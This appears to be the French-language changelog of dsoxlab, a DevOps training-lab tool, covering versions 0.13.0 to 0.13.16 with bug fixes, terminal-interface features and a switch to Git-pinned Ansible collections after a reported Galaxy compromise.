# Journal des modifications

**Langue :** [English](./CHANGELOG.md) · [Français](./CHANGELOG.fr.md)

Toutes les modifications notables du projet sont documentées dans ce fichier.

Le format s'appuie sur [Keep a Changelog](https://keepachangelog.com/fr/1.1.0/),
et le projet suit le [versionnage sémantique](https://semver.org/lang/fr/).

## [Non publié]

## [0.13.16] - 2026-12-29

### Corrigé

- **`reset` sur un lab shell ne laisse plus le terminal de l'apprenant dans un
  dossier supprimé** (#542). Le dossier de travail était supprimé puis recréé :
  le shell ouvert par `run` gardait un dossier qui n'existait plus, `ls` n'y
  montrait rien et `check` échouait, juste après le geste que les énoncés
  conseillent. `reset` vide désormais le dossier et y recopie les fichiers de
  départ ; `clean` le supprime toujours.
- **Un dossier courant supprimé n'est plus pris pour un programme absent.**
  `check` affichait `"[Errno 2] No such file or directory" is not installed`,
  avec le code 127. Il dit maintenant que le dossier n'existe plus et donne le
  `cd` qui y ramène, avec le code 2.

## [0.13.15] - 2026-12-28

### Sécurité

- **dsoxlab n'installe plus aucune collection Ansible depuis Galaxy.**
  galaxy.ansible.com a été compromis (attaque datée du 2026-12-07), et une
  collection s'exécute sur le control node avec les droits du compte.
  `doctor --fix` et `catalog add` proposaient `ansible-galaxy collection
  install <noms>`, ou `-r requirements.yml` à noms Galaxy : les deux allaient
  chercher sur Galaxy. Ils ne jouent plus qu'un `requirements.yml` dont chaque
  entrée est une source Git (`type: git`, commit exact), avec `--no-deps`, pour
  que les dépendances ne soient pas non plus résolues sur Galaxy : le catalogue
  les écrit dans le même fichier. Un fichier qui porte une seule entrée à la
  manière de Galaxy n'est jamais joué ; le contrôle reste rouge, nomme ce qui
  manque et dit pourquoi. L'ancien repli `requirements.git.yml` est encore lu
  tant qu'un catalogue n'a pas converti son `requirements.yml`. Le catalogue du
  test de livraison déclare désormais `ansible.posix` 2.1.0 par son commit.

## [0.13.14] - 2026-12-26

### Corrigé

- **`doctor --fix` installe les collections Ansible d'un catalogue même quand
  Galaxy est en panne** (#538). Le 2026-12-26, galaxy.ansible.com répondait 503,
  et `ansible-galaxy collection install -r requirements.yml` échouait : un poste
  neuf ne pouvait jouer aucun lab `vm`. Un catalogue peut désormais fournir un
  `requirements.git.yml` à côté de son `requirements.yml`, au même format,
  chaque collection et ses dépendances prises sur leur dépôt Git, sur un tag.
  `doctor --fix` ne le joue que si l'installation depuis Galaxy échoue, et il le
  dit. Mesuré pendant la panne : `ansible.posix` s'installe depuis Git, et le
  contrôle passe de l'échec au vert. Une dépendance laissée au nom seul est
  encore cherchée sur Galaxy : elle doit donc figurer aussi. Le catalogue du
  test de livraison déclare ce repli.
- **Les noms des machines du lab se résolvent pour tous les outils du poste,
  plus seulement pour `ssh`** (#535). Sur un poste équipé par dsoxlab seul,
  `ssh web1.lab` marchait grâce au fragment `~/.ssh/config.d`, mais
  `curl -I http://web1.lab` répondait `Could not resolve host`. `provision`
  écrit désormais un bloc `# BEGIN dsoxlab <id-du-catalogue>` dans
  `/etc/hosts`, réécrit à chaque `provision` et retiré par `destroy`, comme le
  fragment SSH. Le fichier est écrit directement s'il est inscriptible, sinon
  par `sudo tee` (`sudo -n` hors terminal, pour ne jamais rester bloqué sur une
  demande de mot de passe). Un échec ne fait pas échouer le `provision` : il est
  signalé, avec ce qu'il empêche. Une ligne hors du bloc qui donne une autre
  adresse à l'un de ces noms est signalée aussi, la première ligne l'emportant.
  Mesuré dans un conteneur Debian 13 avec un compte non root :
  `getent hosts web1.lab` répond après `provision`, et plus après `destroy`.

## [0.13.13] - 2026-12-26

### Corrigé

- **Plus de `Warning: Permanently added` à chaque connexion à une machine de
  lab** (#532). Les machines de lab sont recréées à chaque cycle : dsoxlab ne
  garde donc pas leur clé (`UserKnownHostsFile /dev/null`), et OpenSSH
  affichait l'avertissement à chaque `ssh`, pas seulement au premier. Le
  `ssh_config` généré (et le fragment de `~/.ssh/config.d` qui le recopie),
  `dsoxlab ssh` et la session ouverte sur un hôte de rôle posent maintenant
  `LogLevel ERROR`. Les vraies erreurs restent affichées : mesuré sur une
  machine de lab, une clé refusée affiche toujours
  `Permission denied (publickey,…)` et un port injoignable `No route to host`.
- **Un `setup.yaml` en échec d'un lab shell nomme de nouveau sa tâche sur un
  terminal en couleur.** Ansible colore la ligne `fatal:` quand `TERM` le
  permet, et l'extraction ancrée sur `^fatal:` ne la trouvait plus :
  l'apprenant ne lisait que `setup.yaml a échoué (rc=2)`. Les codes de couleur
  sont maintenant retirés d'abord.

## [0.13.12] - 2026-12-23

### Corrigé

- **La commande Terraform de `doctor` fonctionne sur une Debian minimale**
  (#521). Elle appelait `wget`, `gpg` et `lsb_release`, absents d'une Debian 13
  neuve. La ligne du dépôt s'écrivait alors sans nom de version, et tout
  `apt update` suivant échouait sur `Malformed entry 1 in list file
  /etc/apt/sources.list.d/hashicorp.list`. La commande installe maintenant
  `curl` et `gpg` d'abord, et lit le nom de version dans `/etc/os-release`.
  Jouée pour de vrai dans un conteneur `debian:13`, elle installe Terraform.
  `docs/learner.fr.md` reprend les mêmes lignes.
- **Un Terraform absent est de nouveau détecté** (#522). `instructor bootstrap`
  affichait `terraform : OK` sans Terraform, et `provision` s'arrêtait sur une
  erreur brute, `[Errno 2] No such file or directory: 'terraform'`. Depuis la
  0.1.77, `run_command(check=False)` ne lève plus quand le binaire manque, et
  la détection attendait toujours une exception. `provision` dit maintenant
  que Terraform manque et où l'installer.

## [0.13.11] - 2026-12-19

### Modifié

- **`validate-structure --check-urls` suit des règles de consultation
  uniformes pour les leçons qu'il vérifie.** Le user-agent nomme désormais
  l'outil, sa version et sa page : `dsoxlab-doc-url-check/0.13.11
  (+https://www.stephane-robert.info/docs/dsoxlab/)`, et toutes les requêtes
  d'une exécution portent le même identifiant `X-Dsoxlab-Run`. Le contrôle
  n'envoie que des `HEAD`, 5 requêtes par seconde au plus, une à la fois, et 150
  URL distinctes au plus par exécution ; les suivantes sont listées comme non
  vérifiées.
- **Un `GET` ne part plus qu'après un `405`**, et ce repli est signalé. Un `403`
  ne déclenche plus de `GET`.

### Corrigé

- **Une requête bloquée par la protection du site n'est plus annoncée comme un
  lien cassé.** Un `403`, ou un `202` qui porte `x-amzn-waf-action: challenge`,
  dit désormais « bloqué par la protection du site » et n'est pas réessayé. Un
  `429` respecte `Retry-After`, puis attend un peu plus à chaque fois, trois
  tentatives au plus. Ces cas sont listés avec les URL injoignables et ne font
  pas échouer la commande : ils ne disent rien du lab.
- **Les libellés des barres de progression suivent la langue de l'interface.**
  `check` affichait `Collecte des tests…` sous `DSOXLAB_LANG=en`, et une
  session française lisait `Running setup.yaml…`, `Terraform init…` et
  `Planning…`. Ces libellés passent désormais par les tables de traduction, et
  le garde-fou i18n les contrôle.

## [0.13.10] - 2026-12-18

### Corrigé

- **Un `cleanup.yaml` en échec nomme la tâche et l'hôte** (#504). Son message
  s'arrêtait à `(rc=4, status=failed).` : un `clean` ou un `reset` qui échouait
  sur un hôte injoignable ne disait pas lequel. Il donne désormais le même
  détail qu'un `setup.yaml` en échec : chaque tâche en échec avec son hôte,
  `injoignable` quand c'est le lien qui manque, et le chemin de la sortie
  complète d'Ansible.
- **La cause d'une tâche Ansible en échec suit la langue de l'interface**
  (#505). Sous `DSOXLAB_LANG=en`, le détail d'un `setup.yaml` ou d'un
  `cleanup.yaml` en échec disait encore `injoignable` ou `échec`. Il dit
  désormais `unreachable` ou `failed`.
- **`doctor --fix` installe qemu sur Ubuntu 26.04** (#496). Il demandait à apt
  le paquet `qemu-kvm`, qu'Ubuntu 26.04 ne fournit plus : l'installation
  s'arrêtait là. Sur Debian et Ubuntu, il installe désormais `qemu-system-x86`,
  présent d'Ubuntu 22.04 à 26.04 et sur Debian 12 et 13, et qui amène
  `qemu-img`. AlmaLinux et les autres systèmes Red Hat gardent `qemu-kvm`.
- **`doctor --fix --zellij` installe Zellij 0.46.1** (#498). Avec la 0.45.1, un
  panneau ouvert depuis l'espace pouvait rester invisible
  (zellij-org/zellij#5650) ; la 0.46.1 corrige ce défaut. `support` indique
  désormais la version de Zellij.
- **Dans le `tui`, un lab dont l'environnement a disparu se relance** (#459).
  Quand les machines du lab actif avaient été détruites ailleurs, `s` refusait
  parce que le lab restait actif, et `r` refusait parce qu'il n'y avait rien à
  reprendre : aucune touche ne sortait de cet état. `s` relance désormais le
  lab, après avoir fermé son ancien onglet.
- **La vue Labs du `tui` s'ouvre sur le lab actif** (#497), et revient sur le
  lab que vous aviez choisi après un passage par une autre vue.
- **`doctor --fix` n'écrit plus en root dans l'installation de dsoxlab**
  (#508). Le playbook du poste trouvait son Python par un `PATH` qui commence
  par l'environnement de dsoxlab : ses tâches tournaient en root avec ce Python,
  qui y laissait des fichiers de cache appartenant à root. Le
  `uv tool install --reinstall` ou la mise à jour suivante s'arrêtait alors à
  mi-chemin et supprimait la commande `dsoxlab`. Le playbook tourne désormais
  avec le Python du système, `/usr/bin/python3`. Si vous avez déjà lancé
  `doctor --fix`, rendez ces fichiers à votre compte avant de mettre à jour :
  `sudo chown -R "$USER": "$(uv tool dir)/dsoxlab"`.
- **`doctor --fix` installe Docker, Terraform et Incus sur une Ubuntu 26.04
  neuve** (#507). Déclarer leurs dépôts apt demande `python3-debian`, absent
  d'un système neuf : le playbook l'installe désormais au besoin. Un playbook en
  échec est aussi imputé à la première étape qui manque encore, et non à une
  étape déjà faite, et l'échec d'une de ses autres tâches se dit désormais.
- **Le bandeau LAB ACTIF du `tui` n'affiche plus `r` et `x`** (#499). Ces
  touches agissent sur le lab sélectionné, pas sur le lab actif : le bandeau
  promettait la mauvaise cible. Il nomme le lab actif ; les actions restent dans
  le détail du lab sélectionné.

## [0.13.9] - 2026-12-17

### Corrigé

- **L'onglet Résultats du `tui` affiche le libellé que l'auteur a écrit pour
  chaque critère** (#500). Il en fabriquait un à partir de l'identifiant :
  `blob-altere-designe` devenait « Blob altere designe », sans ses accents et
  dans les mêmes mots quelle que soit la langue de l'interface. `check --json`
  donne désormais un `label` par critère, dans la langue de l'interface, et
  l'onglet le lit. Sans libellé déclaré, l'onglet garde l'identifiant.

## [0.13.8] - 2026-12-16

### Corrigé

- **Le titre d'un bloc de code s'affiche** (#494). Dans un cours ou un énoncé,
  `title="/etc/exports"` dit quel fichier modifier, et ni `course`, ni
  `challenge`, ni `tui` ne le montraient. Les deux interfaces lisent maintenant
  l'en-tête du bloc de la même façon et affichent son langage et son titre :
  `text · /etc/exports`. Dans le terminal, cet en-tête prend la place de la
  ligne vide en haut du bloc, donc un cours ne s'allonge pas. Dans le `tui`, un
  titre trop long pour la bordure s'écrit en entier au-dessus du bloc, et les
  boutons copier et coller restent. Signalé par Vincent Martel (@vmartel08).

### Ajouté

- **Le catalogue Rudder rejoint les catalogues connus.**
  `dsoxlab catalog add rudder` l'installe : un serveur Rudder et deux agents, de
  l'installation à l'audit d'un parc.
- **`validate-structure` vérifie qu'un `feedback` déclaré suit le type du
  lab.** Un `lab` guidé enseigne et montre le message entier d'un contrôle
  raté : `first-line` ou `verdict` y est refusé (`metadata_feedback_lab_guide`).
  Un `challenge` ou un `capstone` évalue : `full` y donnerait la réponse et est
  refusé (`metadata_feedback_epreuve_ouverte`). Le défaut du moteur suivait
  déjà cette règle ; seule une valeur déclarée pouvait la contredire, et le
  moteur l'applique toujours. La règle est écrite dans le guide de l'auteur de
  catalogue. Aucun des 55 labs qui déclarent `feedback` dans les catalogues du
  poste n'est touché.

## [0.13.7] - 2026-12-13

### Corrigé

- **`start` crée la clé SSH du catalogue quand elle manque** (#485). Un
  catalogue installé par `catalog add` n'a jamais de `ssh/` : la clé est propre
  au poste et n'est pas versionnée. `start` sur un lab VM s'arrêtait sur « il
  manque : Clé SSH du catalogue » et proposait `dsoxlab doctor`, qui ne répare
  rien et qui, lancé d'un autre répertoire, ne regarde même pas le catalogue
  (« Tout est prêt »). `start` crée maintenant la clé, comme
  `instructor bootstrap`, et continue. Pour un autre prérequis manquant, il
  affiche la commande qui répare chaque contrôle, et la reprise devient
  `dsoxlab doctor --fix`, avec `--lab-home` quand le répertoire courant est hors
  du catalogue. Le remède de `doctor` pour la clé nomme aussi le catalogue.
- **`run` refuse une machine montée par un autre clone du même catalogue**
  (#486). Deux clones partagent le `repo.id`, donc le state Terraform : le
  second réutilisait la machine du premier, qui porte la clé SSH du premier, et
  Ansible échouait en `Permission denied`. `run` compare maintenant la clé
  publique du clone consigné dans la provenance (#345) à la sienne, s'arrête
  avant tout playbook, nomme le dossier propriétaire et donne les deux gestes :
  jouer le lab depuis ce dossier, ou y retirer la machine. Un clone déplacé ou
  une clé copiée ne sont pas refusés.

### Interne

- **Les tests unitaires ne lisent plus les préférences du poste.** Un réglage
  enregistré dans l'espace (`interface.lang`, verbosité d'Ansible, vérification
  des mises à jour) faisait échouer six tests en local, pendant que la CI
  passait.

## [0.13.6] - 2026-12-12

### Ajouté

- **`z` remet le lab à zéro depuis l'espace de formation** (#476). Il fallait
  un second terminal et `dsoxlab reset`. Après une confirmation qui prévient
  que le travail local est supprimé, l'onglet du lab se ferme, le lab est
  remis à zéro, et son onglet se rouvre sur le lab remis à zéro.
- **`v` soumet le lab actif** (#477), après confirmation. Les résultats
  restent affichés jusqu'à Entrée.
- **Le provider d'un catalogue qui en déclare plusieurs se choisit depuis
  l'espace** (#480). Le détail du catalogue affiche le provider en service, et
  `m` en choisit un parmi ceux déclarés, appliqué par `use --provider`. `s` sur
  un lab VM d'un catalogue sans provider choisi propose d'abord ce choix, au
  lieu d'un démarrage qui échouait dans son panneau.
- **La langue devient un réglage du poste, `interface.lang`** (#482) :
  `auto`, `fr` ou `en`. `DSOXLAB_LANG` et `use --lang` (un catalogue) passent
  toujours avant ; il passe avant la locale du système. Choisi dans les
  Paramètres de l'espace, il bascule aussitôt le tableau de bord.

### Modifié

- **F10 demande confirmation quand un programme tourne encore dans un terminal
  de lab** (#479). F10 quittait aussitôt, et un éditeur resté ouvert perdait ce
  qu'il n'avait pas enregistré. Il nomme désormais le programme et le lab
  (« nano tourne encore dans le lab … ») et attend Entrée ; avec des shells au
  repos, il quitte toujours aussitôt. Sur un lab VM, un programme lancé sur la
  machine distante n'est pas vu : seul le `ssh` local l'est.
- **Les réglages à liste fermée se choisissent avec ↑ ↓ au lieu de se taper**
  (#481) : `logging.level`, `interface.mouse`, `catalogs.check_updates`,
  `ansible.verbosity` et le nouveau `interface.lang`. Les entiers à large plage
  se tapent toujours.
- **Zellij 0.45.1 est le minimum** de l'espace de formation. `dsoxlab tui`
  refuse un Zellij plus ancien en disant pourquoi, et `doctor` le signale avec
  son remède. Une version illisible est rendue inconnue, jamais conforme.

### Corrigé

- **`dsoxlab tui` lancé dans une session Zellij rejoint l'espace** (#475) au
  lieu de refuser : dans la session de l'espace, il revient à l'onglet du
  tableau de bord ; depuis une autre session, il bascule sur l'espace s'il est
  ouvert, et dit quoi faire sinon.
- **`r` sur l'écran Catalogues reprend le lab actif** (#478) au lieu de
  refuser avec « Ce lab n'est pas l'environnement actif ».

## [0.13.5] - 2026-12-12

### Corrigé

- **Après `reset`, l'espace de formation peut de nouveau reprendre et
  nettoyer le lab** (#469). `reset` effaçait la préparation du lab sans en
  noter une nouvelle : l'espace voyait un lab actif qu'on ne pouvait pas
  reprendre, et refusait `s`, `r` et `x`. Seul `dsoxlab clean` en ligne de
  commande permettait d'en sortir. Un `reset` réussi laisse maintenant le lab
  actif et à reprendre, comme `run`. Dans l'espace, `s` ramène à l'onglet du
  lab resté ouvert, `x` confirmé ferme l'onglet et nettoie, puis `s` propose
  de relancer le lab. Un `reset` en échec ne note rien.
- **Une seule session de l'espace, rejointe par le `dsoxlab tui` suivant**
  (#468). L'espace tourne maintenant dans une session Zellij nommée
  `dsoxlab`. Un second `dsoxlab tui` lancé pendant que le premier est ouvert
  la rejoint (« Reprise de l'espace de formation déjà ouvert. ») au lieu
  d'ouvrir une seconde session avec ses propres onglets. Une session terminée
  est signalée puis remplacée, jamais réutilisée en silence.
- **Le lab de démonstration nomme correctement ses critères** (#472). Les
  critères de `premiers-pas` sont déclarés avec leurs libellés : « Le mot de
  l'indice », et non plus « le mot de l indice », tiré du nom de la fonction
  de test. `check` affiche aussi le libellé du critère déclaré pour un lab
  guidé. Les messages de réparation de la démo suivent la langue de
  l'apprenant : un apprenant anglophone lisait du français.
- **`submit` ne conseille `dsoxlab destroy` que pour un lab qui a des
  machines** (#470). Sur un lab `shell`, il finit maintenant par « Vous
  pouvez enchaîner avec dsoxlab run <lab>. ».
- **Les étapes de `doctor --fix --zellij` sont numérotées à partir de 1**
  (#471). Le plan restreint gardait le numéro que l'étape avait dans le plan
  complet : « Plan : 1 étape(s) », puis « 2. … ».

## [0.13.4] - 2026-12-12

### Corrigé

- **Une touche de catalogue agit sur le catalogue surligné.** Sur l'écran
  Catalogues, les flèches déplacent la surbrillance, mais `u`, `U`, `i`, `a`
  et `d`, ainsi que le bloc « Sélection », suivaient le dernier catalogue
  ouvert : avec `linux` surligné, `u` mettait à jour `ardoise`. Ils suivent
  désormais la ligne surlignée, et la confirmation la nomme.
- **Un catalogue dont un lab est actif le dit avant une mise à jour.** Chaque
  catalogue transmet maintenant son propre lab actif à l'espace de formation.
  `u` et `d` sont grisés pour ce catalogue, les presser explique qu'il faut
  d'abord nettoyer le lab, et les détails affichent « Lab actif : <lab> ».
  Avant, `u` était proposé, puis refusé par dsoxlab sans raison visible.
- **Un onglet par lab** (#459). Un lab s'ouvre dans un onglet nommé
  « <lab> · <catalogue> ». Démarrer ou reprendre un lab dont l'onglet est
  ouvert renvoie à cet onglet au lieu d'en ouvrir un second. Un onglet de lab
  fermé à la main est signalé, et rien n'est détruit : le lab reste actif et
  `r` le reprend.
- **Le nettoyage ferme l'onglet du lab.** Après `x` et sa confirmation,
  l'espace de formation ferme lui-même l'onglet du lab, puis nettoie. La
  confirmation de `dsoxlab clean` dans le terminal est conservée.
- **Un démarrage refusé relit l'état** (N26). Quand un lab s'était terminé
  ailleurs, un `s` refusé gardait l'ancien état à l'écran, et un second `s`
  était refusé de la même façon. L'espace relit désormais l'état et garde la
  raison affichée.
- **`doctor` n'exige plus de catalogue sur un poste de VM** (#404). Sans
  `meta.yml` mais avec un hyperviseur local qui répond, le poste sert à
  `dsoxlab vm` : l'absence de catalogue s'affiche en information, et
  `doctor --strict` peut réussir. Le moyen de commencer reste affiché :
  « Labs détectés : 0 labs. Pour commencer : dsoxlab demo, ou dsoxlab catalog
  add linux ». Sans hyperviseur, le catalogue reste requis.

## [0.13.3] - 2026-12-11

### Corrigé

- **L'espace de formation montre ce que dsoxlab fait tourner sur le poste**
  (#443). Un onglet « 6 Ressources », ou la touche `6`, ouvre une fenêtre
  par-dessus l'espace de formation. Son haut dessine l'état du poste en barres
  colorées : CPU, mémoire (la part de dsoxlab dans une autre couleur), charge
  rapportée au nombre de cœurs, disque racine et chaque pool libvirt. En
  dessous, les machines et conteneurs que dsoxlab fait tourner, tous
  catalogues confondus : machines KVM, instances Incus et conteneurs des
  services de labs, chacun avec son catalogue, son état (en cours, en pause,
  arrêtée) et sa mémoire. On en choisit un avec les flèches, puis `a`
  l'arrête, `p` le met en pause, `s` le démarre, et `d` le détruit après une
  confirmation qui dit que c'est irréversible ; on revient ensuite sur la
  fenêtre. Une machine passe par les commandes du catalogue qui l'a
  provisionnée (`infra stop|pause|start --host`, `destroy --host`), lancées
  depuis ce catalogue : Terraform et le verrou restent cohérents. Un
  conteneur `dsoxlab-*` passe par docker. Une machine n'est attribuée à un
  catalogue que si elle le confirme elle-même (l'UUID du domaine pour KVM,
  les clés `user.dsoxlab.*` pour Incus) : une machine créée à la main sous le
  nom d'une ancienne machine de dsoxlab n'est ni listée ni touchée. Une source
  dont l'outil ne répond pas se dit « non mesurée », jamais vide. Le même
  inventaire existe en ligne de commande, en lecture seule :
  `dsoxlab infra resources`, et `--json` pour un script.
- **Une note n'est plus une réussite** (#444). `dsoxlab status` affichait
  « validé » dès qu'un lab avait une note, même 0 ou 67 sur 100, et
  `dsoxlab progress` le comptait parmi les labs validés. Un lab est désormais
  validé quand une tentative a réussi tous ses contrôles, ou, pour un lab qui
  déclare `exam_passing_score`, quand une tentative a atteint ce seuil sans
  contrôle bloquant en échec. La note seule ne décide pas, parce que les
  indices abaissent le maximum : un lab entièrement réussi avec un indice vaut
  moins que le maximum, et il est validé. Un lab noté sans réussite affiche un
  nouvel état, « tenté », avec sa meilleure note. `progress --json` ajoute un
  compte `passed` à côté d'`attempted`. `next` ne change pas : il passe
  toujours au lab suivant dès qu'un lab est noté.
- **`q` demande confirmation avant de quitter l'espace de formation.** Sur le
  tableau de bord, `q` fermait d'un coup tous les onglets de lab. Il demande
  désormais confirmation, et Esc garde l'espace ouvert. F10 quitte
  encore aussitôt dans cette version.

## [0.13.2] - 2026-12-11

### Ajouté

- **Scinder le terminal d'un lab.** La barre au-dessus du terminal porte un
  bouton « s Scinder le terminal ». Un clic coupe le terminal en deux : celui
  du haut reste en place, un « Terminal 2 » s'ouvre dessous et prend la main.
  Il rouvre la même session que le terminal du lab : le même dossier pour un
  lab shell, la même connexion SSH pour un lab VM. On peut ainsi éditer un
  fichier en haut et taper ses commandes en bas. `exit` ferme le terminal du
  bas. Le plugin demande pour cela une permission de plus, « exécuter des
  actions » (`RunActionsAsUser`) : Zellij la demande une fois.
- **Une aide complète, accessible sur tous les écrans.** Un bouton « ? Aide »
  en haut à droite, sur l'espace de formation comme sur l'onglet d'un lab, et
  la touche `?` dans l'espace de formation. L'aide présente DSOXLab et ce qu'on
  y gagne, le déroulé d'un lab, le démarrage et les onglets de l'espace de
  formation, l'écran d'un lab, un premier lab pas à pas, le copier-coller,
  le terminal scindé, les résultats, les indices, les déplacements, le compte
  et un tableau « quand ça coince », avec des schémas en texte. Dans un lab,
  elle s'ouvre dans un panneau flottant ; dans l'espace de formation, elle
  remplace l'écran le temps de la lecture. Échap ou `q` la ferme.
- **La version en cours s'affiche dans l'en-tête**, à gauche du bouton d'aide.

### Modifié

- **L'en-tête de l'espace de formation dit « Votre espace de formation ».**
- **Le titre du terminal d'un lab ne répète plus les raccourcis** : « Terminal
  local » ou « SSH », puisque la barre du bas les affiche déjà. Sans le plugin,
  où il n'y a pas de barre du bas, le titre garde ses raccourcis.

### Corrigé

- **La barre au-dessus du terminal n'était jamais visible.** Zellij traçait la
  bordure du terminal sur la seule ligne de ce panneau sans cadre : le bouton
  « Coller le code copié » existait depuis la 0.13.0 sans qu'on le voie. La
  barre prend désormais deux lignes (mesuré sur Zellij 0.45.1 et 0.46.1).
- **La ligne du lab en cours n'est plus décalée d'une colonne** dans la liste
  des labs. Son repère `▶` a une forme emoji que certains terminaux dessinent
  sur deux colonnes ; il devient `►`, qui n'en a pas.

## [0.13.1] - 2026-12-11

### Modifié

- **`dsoxlab tui` et `--immersive` passent en bêta**, et ne sont plus
  expérimentaux : testés et maintenus, avec des touches et des écrans qui
  peuvent encore changer d'une version à l'autre. L'aide et le guide de
  l'apprenant le disent ; la section du guide devient « Mode immersif et espace
  de formation (bêta) ».
- **Les boutons copier et coller d'un bloc de code ont leurs propres couleurs**
  dans le cours : bleu pour copier, vert pour coller. Ils partageaient le gris
  des indications et se lisaient comme des étiquettes.
- **Un bloc `text` n'a plus de boutons copier et coller** (de même pour `txt`,
  `plain`, `plaintext`, `output`) : il montre une sortie ou un fichier, pas une
  commande à lancer. Un clic copie toujours ses lignes.
- **Un message sur le cadre du cours ne recouvre plus son titre.** Après un
  collage, « Texte envoyé : Terminal local - F6 colonne / F7 F8 panneau / F10
  quitter #1 » passait par-dessus le titre « Cours », coupé au milieu d'un mot.
  Le message nomme désormais le terminal sans l'aide de son titre (« Texte
  envoyé : Terminal local »), n'affiche le numéro du panneau que s'il y a
  plusieurs terminaux, et se coupe avec `…` avant le titre quand le cadre est
  trop étroit.
- **Le compte est une pastille de couleur dans l'espace de formation** : verte
  « Connecté », rouge « Non connecté », orange « Session à renouveler ». Un clic
  sur une pastille rouge ou orange lance la connexion. L'adresse du portail n'y
  figure plus, et l'état du compte a quitté l'en-tête, où il répétait le bloc
  Compte.
- **L'en-tête de l'espace de formation écrit le nom DSOXLab**, et non
  `dsoxlab`, qui reste le nom de la commande.

### Ajouté

- **`doctor --fix --zellij` installe Zellij seul**, le seul composant dont
  `dsoxlab tui` a besoin : la release éprouvée avec dsoxlab (0.45.1), somme
  SHA256 contrôlée, dans `~/.local/bin`, sans sudo. Rien d'autre n'entre au
  plan : ni Docker, ni Incus, ni KVM, pas même une étape requise qui manque au
  catalogue. `--fix --clients` installait Zellij aussi, mais avec Docker et
  Incus par sudo. `--zellij` est refusé sans `--fix`, et avec `--clients` ou
  `--all`, qui le contiennent déjà.

### Corrigé

- **Sur un compte neuf, `dsoxlab tui` ouvrait un shell nu au lieu de l'espace
  de formation.** Zellij 0.45.1, la version qu'installe `doctor`, ignore
  `--layout` quand `~/.config/zellij` n'existe pas : il ouvrait sa disposition
  par défaut et le plugin ne se chargeait jamais. Mesuré sur une VM Ubuntu
  24.04 neuve, quatre fois sur quatre ; un poste de développement ne le voit
  jamais, le dossier y existe. dsoxlab passe désormais `--config-dir` (le
  dossier jetable de la session) à chaque Zellij qu'il lance, `tui` comme
  `--immersive`.
- **`doctor` affiche la commande qui installe Zellij seul** quand il manque :
  `dsoxlab doctor --fix --zellij`. Seul `--fix --clients` s'affichait.
- **`dsoxlab tui` nomme la commande tapée quand il refuse.** Sans Zellij, dans
  une session Zellij ou hors d'un terminal interactif, il parlait de
  `--immersive`, une option que personne n'avait écrite, et renvoyait vers
  zellij.dev. Il donne désormais `dsoxlab doctor --fix --zellij`, et rappelle
  que chaque lab se joue aussi sans lui (`dsoxlab start <lab>`). Les messages
  de `--immersive` donnent la même commande.
- **L'installateur de Zellij refuse hors de Linux.** La release téléchargée
  est un binaire Linux ; sur un Mac à processeur Intel, le contrôle
  d'architecture passait, et un exécutable que macOS ne sait pas lancer aurait
  été installé.
- **Le guide de l'apprenant donne la version de Zellij éprouvée** (0.45.1 ;
  la 0.46 fonctionne aussi) au lieu de « 0.41 ou plus récente », qu'aucun test
  n'appuyait, et précise que `doctor` ne contrôle aucune version minimale.
- **Le message d'un type de lab non pris en charge n'exige plus un lab VM** :
  les labs shell s'ouvrent aussi en mode immersif.
- **`login` : Entrée sur une ligne vide colle le presse-papiers.** Dans l'espace
  de formation, un collage au clavier n'arrivait pas toujours dans le panneau de
  connexion, et l'invite redemandait à chaque Entrée. L'invite lit désormais le
  presse-papiers elle-même (`wl-paste`, `xclip`, `xsel`, `pbpaste`, ou
  `powershell.exe` sous WSL), dit combien de caractères elle a lus, et le dit
  quand le presse-papiers est vide. En SSH rien n'est lu : ce presse-papiers
  serait celui de la machine distante.
- **Zellij ne redemande plus les droits du plugin à chaque lancement.** Le
  tableau de bord, le cours du lab et la barre de collage sont le même fichier
  de plugin, et chacun demandait une liste de droits différente. Zellij garde
  une entrée par fichier et la remplace à chaque demande : dès qu'un lab était
  ouvert, les deux droits de la barre de collage remplaçaient les sept accordés
  au lancement, et le `dsoxlab tui` suivant redemandait. Les trois demandent
  désormais les mêmes sept droits. Mesuré sur Zellij 0.45.1 avec un cache neuf :
  le plugin de la 0.13.0 redemande au second lancement, celui-ci non.
- **Le panneau survolé par la souris prend le focus** (`focus_follows_mouse`,
  quand la souris de Zellij est active). Un collage (Maj+clic droit,
  Ctrl+Maj+V) arrivait dans le panneau qui avait le focus, souvent le cours, et
  non dans le terminal pointé. Zellij ne colle pas sur un simple clic droit : ce
  clic va à Zellij, qui l'ignore dans un panneau de shell (mesuré sur 0.45.1).
- **Plus de menu au clic droit avec Zellij 0.46.** Zellij 0.46 ouvre un menu au
  clic droit, absent de la 0.45. L'espace de formation le coupe
  (`context_menu_enabled false`) pour se comporter de la même façon avec les
  deux versions ; la 0.45.1 ignore l'option et démarre normalement (mesuré).

## [0.13.0] - 2026-12-10

### Ajouté

- **`dsoxlab tui` : l'espace de formation.** Catalogues, labs, recherche,
  réglages et journaux dans une seule interface Zellij plein écran ; `s` lance
  le lab sélectionné dans son propre onglet (cours, challenge et résultats à
  gauche, terminal du lab à droite), Alt+q y revient. Cette entrée manquait
  aux notes de la 0.13.0.

### Modifié

- **Le code du plugin est mutualisé et découpé, sans changer ce qui s'affiche.**
  Un seul traducteur, une seule fenêtre de liste et un seul chemin de thème
  remplacent leurs copies ; `main.rs` passe de 3151 à environ 1500 lignes
  (résultats et tests dans leurs fichiers) et la mise en page empilée du tableau
  de bord est découpée en parties nommées. Un test de référence compare 2296
  lignes d'écrans : tout changement visuel le fait échouer.
- **`ardoise` n'est plus listé parmi les catalogues officiels.** Il reste au
  manifeste en brouillon : `dsoxlab catalog list` et la table du README ne le
  montrent plus, et le contrôle du manifeste reste vert.
- **F9 n'est plus annoncée là où elle ne fait rien.** Dans l'espace de formation,
  la session est partagée par plusieurs labs : F9 (un terminal pour un lab) n'y est
  pas liée, et le pied de page comme l'aide la proposaient quand même. Les deux ne
  la montrent plus que dans un lab lancé seul.
- **Actualiser est une action, plus un onglet.** `R Actualiser` sort de la rangée
  des vues et passe dans la barre du bas des écrans principaux.
- **L'espace de formation suit le thème choisi.** Il restait sombre alors que les
  onglets de lab suivaient `DSOXLAB_IMMERSIVE_THEME`.
- **Le test de livraison joue les commandes manquantes** : `config show/get/set/reset`,
  `logs list/show` (un provision réussi n'écrit aucune trace Ansible : elle ne
  s'écrit que sur échec) et `tui`
  (refusée hors terminal ; les écrans eux-mêmes se vérifient dans un vrai Zellij).

- **Une seule apparence pour l'espace Zellij, espace de formation comme lecteur de
  lab.** Les deux écrans portent le même en-tête (la pastille `dsoxlab`, puis
  l'endroit où l'on se trouve) et dessinent chaque action comme une touche
